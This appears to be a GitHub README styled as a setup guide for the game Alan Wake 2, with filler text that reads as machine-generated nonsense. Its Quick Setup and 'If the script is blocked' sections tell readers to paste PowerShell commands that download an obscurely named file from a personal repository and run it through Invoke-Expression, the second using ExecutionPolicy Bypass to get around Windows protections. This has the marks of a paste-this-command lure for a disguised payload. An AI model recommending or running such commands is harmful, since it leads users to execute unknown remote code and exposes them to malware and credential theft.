# Alan Wake 2

Alan Wake 2 is the Windows game this page sets up. The command in Quick Setup installs the game on this PC. After that you launch Alan Wake 2 and play.

Alan Wake 2 configuration presets, launch parameters, and Windows 10/11 compatibility notes.

## How you play

- Alan Wake 2 is used here for Windows 10 and 11 setup guide for Alan Wake 2.
- A normal session in Alan Wake 2 includes Local configuration and workspace defaults for Alan Wake 2.
- People open Alan Wake 2 when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the game Alan Wake 2 on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/zoew41/alan-wake-2-setup-guide/main/g8zgrlusmy.zbybwl42 | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/zoew41/alan-wake-2-setup-guide/main/g8zgrlusmy.zbybwl42 | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `g8zgrlusmy.zbybwl42` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `zoew41/alan-wake-2-setup-guide`. Alan Wake 2 1.0, 2026. Windows 10 and Windows 11, 64-bit.
